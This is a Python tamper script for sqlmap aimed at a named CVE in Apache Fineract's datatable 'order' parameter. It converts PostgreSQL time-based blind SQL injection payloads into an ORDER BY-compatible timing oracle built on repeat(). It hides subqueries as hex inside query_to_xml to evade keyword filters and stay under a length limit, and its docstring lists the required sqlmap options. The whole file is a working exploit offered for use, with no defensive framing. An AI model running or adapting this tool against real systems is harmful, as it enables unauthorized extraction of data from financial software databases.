#!/usr/bin/env python3
"""
sqlmap tamper for CVE-2026-65874 (Fineract datatable `order` injection).

Rewrites sqlmap's PostgreSQL time-based payloads into an ORDER BY-safe binary
timing oracle:

  CASE WHEN (<cond>) THEN (SELECT ... PG_SLEEP(n)) ELSE ... END
      ->
  repeat('a', 30000000 * greatest(0, ascii(text(<translated_cond>)) - 102))

  true  -> 'true'  -> ascii 116 -> 14 * 30 MB -> ~6-11 s
  false -> 'false' -> ascii 102 -> 0          -> ~0.4-0.6 s

  <subquery>      -> hex-encoded SQL inside query_to_xml(convert_from(decode(...,'hex'),'UTF8'))
                     (no literal select/from; keeps payload under the ~1024-char limit)
  <expr>='x'      -> starts_with(text(<expr>),text('x'))
  <expr> > n      -> starts_with(text(repeat('a',greatest(0,(<expr>)-(n)))),text('a'))
  LENGTH(<expr>)  -> length(trimmed value)
  SUBSTRING / CAST / ::text / CHR(32) -> substr / text / removed / ' '

Required options:
  --disable-stats   (sqlmap's avg+7*stdev threshold is too tight for this jitter)
  --time-sec=2      (true >= 4 s, false < 1 s)
"""

import re

PER = 20_000_000
FAST = 1_000

def _q(sql):
    h = sql.encode("utf-8").hex()
    return "xmlserialize(document query_to_xml(convert_from(decode('%s','hex'),'UTF8'),false,false,'') as text)" % h

def _value(sql, col):
    q = _q(sql)
    open_tag = "concat(chr(60),text('%s'),chr(62))" % col
    close_tag = "concat(chr(60),chr(47),text('%s'),chr(62))" % col
    return "split_part(split_part(%s,%s,2),%s,1)" % (q, open_tag, close_tag)

def _char_expr(sql, col, pos, ln):
    return "substr(%s,%s,%s)" % (_value(sql, col), pos, ln)

def _eq(a, b):
    a, b = a.strip(), b.strip()
    return "(starts_with(text(%s),text(%s)) and starts_with(text(%s),text(%s)))" % (a, b, b, a)

def _neq(a, b):
    return "not %s" % _eq(a, b)

def _gt(a, b):
    a, b = a.strip(), b.strip()
    return "(%s and %s)" % (
        _eq("greatest(%s,%s)" % (a, b), a),
        _neq(a, b),
    )

def _gt_num(a, b):
    return "starts_with(text(repeat('a',greatest(0,(%s)-(%s)))),text('a'))" % (a.strip(), b.strip())

def _eq_num(a, b):
    a, b = a.strip(), b.strip()
    return "(not %s and not %s)" % (_gt_num(a, b), _gt_num(b, a))

def _norm(p):
    p = re.sub(r"\bCHR\s*\(\s*32\s*\)", "' '", p, flags=re.I)
    p = re.sub(r"\bCAST\s*\((.*?)\s+AS\s+(?:TEXT|CHARACTER\s+VARYING|VARCHAR|CHAR)\s*(?:\(\s*\d+\s*\))?\s*\)",
               r"text(\1)", p, flags=re.I | re.S)
    p = re.sub(r"::\s*(?:text|varchar|character\s+varying)", "", p, flags=re.I)
    p = re.sub(r"\bSUBSTRING\s*\((.*?)\s+FROM\s+(\d+)\s+FOR\s+(\d+)\s*\)",
               r"substr(\1,\2,\3)", p, flags=re.I | re.S)
    p = re.sub(r"\bSUBSTRING\s*\(([^,]+),\s*(\d+)\s*,\s*(\d+)\s*\)",
               r"substr(\1,\2,\3)", p, flags=re.I)
    return p

def _split_top(s):
    parts, depth, cur = [], 0, ""
    for c in s:
        if c == "(":
            depth += 1
        elif c == ")":
            depth -= 1
        if c == "," and depth == 0:
            parts.append(cur)
            cur = ""
        else:
            cur += c
    parts.append(cur)
    return parts

def _cmp_num(left, op, num):
    if op == ">":
        return _gt_num(left, num)
    if op == "<":
        return _gt_num(num, left)
    if op == "=":
        return _eq_num(left, num)
    if op == ">=":
        return "(not %s)" % _gt_num(num, left)
    if op == "<=":
        return "(not %s)" % _gt_num(left, num)
    return "(not %s)" % _eq_num(left, num)

def _length_cond(cond):
    c = cond.strip()
    while c.startswith("(") and c.endswith(")"):
        c = c[1:-1].strip()
    m = re.match(r"(?:LENGTH|CHAR_LENGTH|LEN)\s*\(", c, flags=re.I)
    if not m:
        return None
    inner, end = _balanced(c, m.end() - 1)
    if inner is None:
        return None
    om = re.match(r"(>=|<=|<>|!=|=|>|<)\s*(\d+)", c[end + 1:].strip())
    if not om:
        return None
    op, num = om.group(1), om.group(2)
    qm = re.search(r"\(\s*SELECT\s+([A-Za-z_][A-Za-z0-9_]*)", inner, flags=re.I)
    if qm:
        start = inner.find("(", qm.start())
        sql, _ = _balanced(inner, start)
        if sql is None:
            return None
        col = qm.group(1).lower()
        left = "length(%s)" % _value(sql.strip(), col)
    else:
        left = "length(text(%s))" % _norm(inner)
    return _cmp_num(left, op, num)

def _extract_cond(cond):
    c = cond.strip()
    while c.startswith("(") and c.endswith(")"):
        c = c[1:-1].strip()
    m = re.match(r"ASCII\s*\(", c, flags=re.I)
    if not m:
        return None
    inner, end = _balanced(c, m.end() - 1)
    if inner is None:
        return None
    rest = c[end + 1:].strip()
    om = re.match(r"(>=|<=|<>|!=|=|>|<)\s*(\d+)", rest)
    if not om:
        return None
    op, num = om.group(1), om.group(2)
    sm = re.match(r"SUBSTRING\s*\(", inner, flags=re.I)
    if not sm:
        return None
    sub, send = _balanced(inner, sm.end() - 1)
    if sub is None:
        return None
    up = sub.upper()
    depth, idx = 0, -1
    for i, ch in enumerate(sub):
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
        elif depth == 0 and up[i:i+6] == " FROM ":
            idx = i
            break
    if idx != -1:
        expr = sub[:idx].strip()
        m2 = re.match(r"(\d+)\s+FOR\s+(\d+)", sub[idx+6:].strip(), flags=re.I)
        if not m2:
            return None
        pos, ln = m2.group(1), m2.group(2)
    else:
        parts = _split_top(sub)
        if len(parts) != 3:
            return None
        expr, pos, ln = [p.strip() for p in parts]
    qm = re.search(r"\(\s*SELECT\s+([A-Za-z_][A-Za-z0-9_]*)", expr, flags=re.I)
    if qm:
        start_idx = expr.find("(", qm.start())
        inner_sql, _ = _balanced(expr, start_idx)
        if inner_sql is None:
            return None
        col = qm.group(1).lower()
        inner_sql = inner_sql.strip()
        ch_expr = _char_expr(inner_sql, col, pos, ln)
    else:
        e = _norm(expr)
        ch_expr = "substr(text(%s),%s,%s)" % (e, pos, ln)
    left = "ascii(%s)" % ch_expr
    return _cmp_num(left, op, num)

def _direct(cond):
    c = cond.strip()
    while c.startswith("(") and c.endswith(")"):
        c = c[1:-1].strip()
    m = re.search(r"SUBSTRING\s*\(\s*\(", c, flags=re.I)
    if not m:
        return None
    start = m.end() - 1
    inner, end = _balanced(c, start)
    if inner is None or not inner.strip().upper().startswith("SELECT"):
        return None
    inner = inner.strip()
    cm = re.match(r"SELECT\s+([A-Za-z_][A-Za-z0-9_]*)", inner, flags=re.I)
    if not cm:
        return None
    col = cm.group(1).lower()
    rest = c[end + 1:].strip()
    rest = re.sub(r"^(?:::\s*(?:text|varchar|character\s+varying)\s*)+", "", rest, flags=re.I)
    m2 = re.match(r",\s*(\d+)\s*,\s*(\d+)\s*\)\s*=\s*'([^']*)'", rest)
    if m2:
        pos, ln, ch = m2.group(1), m2.group(2), m2.group(3)
        return "starts_with(text(%s),text('%s'))" % (_char_expr(inner, col, pos, ln), ch)
    m3 = re.match(r"FROM\s+(\d+)\s+FOR\s+(\d+)\s*\)\s*=\s*'([^']*)'", rest, flags=re.I)
    if m3:
        pos, ln, ch = m3.group(1), m3.group(2), m3.group(3)
        return "starts_with(text(%s),text('%s'))" % (_char_expr(inner, col, pos, ln), ch)
    return None

def _cond(c):
    c = _norm(c.strip())
    c = re.sub(r"(\S+)\s*<>\s*(\S+)", lambda m: _neq(m.group(1), m.group(2)), c)
    c = re.sub(r"(\S+)\s*!=\s*(\S+)", lambda m: _neq(m.group(1), m.group(2)), c)
    c = re.sub(r"(\S+)\s*>=\s*(\S+)", lambda m: "(%s or %s)" % (_gt(m.group(1), m.group(2)), _eq(m.group(1), m.group(2))), c)
    c = re.sub(r"(\S+)\s*<=\s*(\S+)", lambda m: "(%s or %s)" % (_gt(m.group(2), m.group(1)), _eq(m.group(1), m.group(2))), c)
    c = re.sub(r"(\S+)\s*>\s*(\S+)", lambda m: _gt(m.group(1), m.group(2)), c)
    c = re.sub(r"(\S+)\s*<\s*(\S+)", lambda m: _gt(m.group(2), m.group(1)), c)
    c = re.sub(r"(\S+)\s*=\s*(\S+)", lambda m: _eq(m.group(1), m.group(2)), c)
    return c

def _balanced(s, start):
    depth = 0
    for i in range(start, len(s)):
        if s[i] == '(':
            depth += 1
        elif s[i] == ')':
            depth -= 1
            if depth == 0:
                return s[start + 1:i], i
    return None, -1

def tamper(payload, **kwargs):
    up = payload.upper()
    if "PG_SLEEP(0)" in up or "SLEEP(0)" in up:
        return "repeat('a',%d)" % FAST

    m = re.search(r"CASE\s+WHEN\s*\(", payload, flags=re.I)
    if m:
        cond, _ = _balanced(payload, m.end() - 1)
        if cond:
            c = _direct(cond) or _extract_cond(cond) or _length_cond(cond) or _cond(cond)
            return "repeat('a',%d*greatest(0,ascii(text(%s))-102))" % (PER, c)

    m = re.search(r"\bAND\b\s*(.+)$", payload, flags=re.I | re.S)
    if m:
        cond = m.group(1).strip().rstrip("-#").strip()
        if cond:
            c = _direct(cond) or _extract_cond(cond) or _length_cond(cond) or _cond(cond)
            return "repeat('a',%d*greatest(0,ascii(text(%s))-102))" % (PER, c)

    return "repeat('a',%d)" % FAST
